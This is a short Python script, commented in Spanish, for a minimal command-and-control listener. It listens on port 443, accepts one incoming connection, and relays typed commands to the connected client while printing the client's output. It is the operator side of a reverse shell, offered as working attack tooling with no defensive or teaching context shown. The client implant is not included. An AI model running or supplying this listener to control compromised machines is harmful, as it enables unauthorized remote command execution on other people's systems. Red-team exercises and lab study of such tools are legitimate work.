#!/usr/bin/env python3
"""
Listener (C2) minimalista para una única sesión:
- Acepta una conexión TCP
- Envía comandos al cliente y muestra la salida
- Ctrl+C cierra de forma ordenada
"""
import argparse
import signal
import socket
import sys


def handle_sigint(sig, frame):
    print("\n[!] Cerrando listener...")
    sys.exit(0)


def parse_args():
    p = argparse.ArgumentParser(description="Minimal C2 listener")
    p.add_argument("--bind", default="0.0.0.0", help="IP de escucha (default: 0.0.0.0)")
    p.add_argument("--port", type=int, default=443, help="Puerto de escucha (default: 443)")
    return p.parse_args()


def main():
    signal.signal(signal.SIGINT, handle_sigint)
    args = parse_args()

    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind((args.bind, args.port))
    server.listen(1)

    print(f"[+] Escuchando en {args.bind}:{args.port} ...")
    client_sock, client_addr = server.accept()
    print(f"[+] Conexión establecida desde {client_addr}")

    try:
        while True:
            cmd = input(">> ").strip()
            if not cmd:
                continue
            if cmd.lower() in {"exit", "quit"}:
                client_sock.sendall(b"exit")
                break
            client_sock.sendall(cmd.encode())
            data = client_sock.recv(8192)
            if not data:
                print("[!] Cliente cerró la conexión")
                break
            print(data.decode(errors="ignore"))
    finally:
        try:
            client_sock.close()
        except Exception:
            pass
        server.close()


if __name__ == "__main__":
    main()
